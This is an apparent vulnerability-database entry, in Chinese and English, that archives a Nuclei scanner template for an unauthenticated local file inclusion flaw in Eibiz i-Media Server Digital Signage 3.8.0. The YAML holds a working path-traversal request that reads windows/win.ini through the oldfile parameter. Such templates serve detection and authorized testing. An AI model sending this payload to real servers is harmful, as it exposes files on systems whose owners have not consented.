---
title: 'eibiz-lfi: Eibiz i-Media Server Digital Signage 3.8.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Eibiz i-Media Server Digital Signage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/eibiz-lfi.yaml
biupoc_url: https://poc.biu.life/ti/n5OwdES8l8r5dhbS2i59xCFFSVa3XgmFkF28BV4weuJtFR_oVVelPcq7AmEuA223YTKMqA168AARMBsYYYfXt89xSB5Aw4AOzBuyVl4m8WFi1v0ZWGAJ_5w5cEDOL0j2
references:
- https://pentest-tools.com/vulnerabilities-exploits/eibiz-i-media-server-digital-signage-380-local-file-inclusion_28983
- https://www.zeroscience.mk/advisories/ZSL-2020-5585.html
- https://s4e.io/tools/eibiz-i-media-server-digital-signage-local-file-inclusion
- https://www.exploit-db.com/exploits/48766
- https://www.vulncheck.com/advisories/eibiz-i-media-server-digital-signage-directory-traversal-vulnerability
---

# eibiz-lfi: Eibiz i-Media Server Digital Signage 3.8.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n5OwdES8l8r5dhbS2i59xCFFSVa3XgmFkF28BV4weuJtFR_oVVelPcq7AmEuA223YTKMqA168AARMBsYYYfXt89xSB5Aw4AOzBuyVl4m8WFi1v0ZWGAJ_5w5cEDOL0j2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Eibiz i-Media Server Digital Signage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Eibiz i-Media Server Digital Signage 3.8.0 is vulnerable to local file inclusion. An unauthenticated remote attacker can exploit this to view the contents of files located outside of the server's root directory. The issue can be triggered through the oldfile GET parameter.

## PoC

```yaml
id: eibiz-lfi

info:
  name: Eibiz i-Media Server Digital Signage 3.8.0 - Local File Inclusion
  author: 0x_akoko
  severity: high
  description: Eibiz i-Media Server Digital Signage 3.8.0 is vulnerable to local file inclusion. An unauthenticated remote attacker can exploit this to view the contents of files located outside of the server's root directory. The issue can be triggered through the oldfile GET parameter.
  reference:
    - https://packetstormsecurity.com/files/158943/Eibiz-i-Media-Server-Digital-Signage-3.8.0-File-Path-Traversal.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,eibiz,packetstorm,windows,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/dlibrary/null?oldfile=../../../../../../windows/win.ini&library=null"

    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 4a0a00473045022100b42e6a5532c6460e4fde7624f641a753a12ef1769a1ea9b0f676e0760465e3fb0220599e3aaec3b125629c1703a03c1a0a4c1b5ba964b90393b4c508edca3fe333ad:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_eibiz-lfi-eibiz-i-media-server-digital-signage-3-8-0-local-file-inclusion.yaml`](../../pocs/2025/2025_eibiz-lfi-eibiz-i-media-server-digital-signage-3-8-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/eibiz-lfi.yaml
- https://pentest-tools.com/vulnerabilities-exploits/eibiz-i-media-server-digital-signage-380-local-file-inclusion_28983
- https://www.zeroscience.mk/advisories/ZSL-2020-5585.html
- https://s4e.io/tools/eibiz-i-media-server-digital-signage-local-file-inclusion
- https://www.exploit-db.com/exploits/48766
- https://www.vulncheck.com/advisories/eibiz-i-media-server-digital-signage-directory-traversal-vulnerability
